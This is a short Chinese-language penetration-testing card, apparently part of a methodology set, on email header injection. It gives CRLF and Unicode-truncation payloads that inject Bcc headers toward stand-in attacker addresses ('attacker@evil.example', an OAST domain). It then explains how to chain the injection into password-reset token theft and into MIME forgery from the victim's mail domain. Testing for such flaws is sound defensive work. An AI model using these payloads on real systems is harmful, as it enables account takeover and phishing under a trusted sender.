# 邮件头注入（Email Header Injection）与账号链式利用卡片

> 当联系表单、邀请/分享、密码重置或通知接口将用户输入直接拼入 SMTP 邮件头（`To`、`Subject`、`From`、`Reply-To`、`Cc`）时，可通过换行符或编码截断注入额外收件人或改写正文，进而串联密码重置劫持或内部钓鱼链。

## 1. 探测载荷与编码变体

1. **标准 CRLF 头注入**：
   - `victim@target.com%0d%0aBcc: <oast_email>`
   - `Test Subject\r\nBcc: attacker@<oast_domain>`
2. **UTF-8 窄化截断（Ghost Bits，Java/SMTP 场景）**：
   - 使用 `\u560d\u560a`（`瘍瘊`）绕过 WAF 对 `\r\n` 的拦截（见 [ghost-bits-cast-test.md](ghost-bits-cast-test.md) §5.6）。
3. **RFC 2047 / 编码绕过**：
   - `=?utf-8?B?...?=` Base64 编码隐藏换行；或利用地址注释/显示名解析差异 `"attacker@evil.example\r\n"@target.com`。

## 2. 链式放大方向

1. **密码重置 / 验证码 / 邀请链接抄送**：在触发重置邮件或团队邀请的邮箱/用户名字段注入 `Bcc:`/`Cc:`，将重置链接或一次性 Token 同步投递到可控邮箱（配合 [authbypass-test.md](authbypass-test.md) 与 [http-host-header-test.md](http-host-header-test.md)）。
2. **多段 MIME 伪造**：注入 `Content-Type: multipart/mixed; boundary=...` 劫持官方发信域发送任意 HTML/附件内容。

## 3. 判定标准

- 仅提交「接口返回 200」不够，必须验证目标邮箱或监听端收到注入后的邮件头/抄送邮件，或证明成功截获重置 Token 完成账号接管。
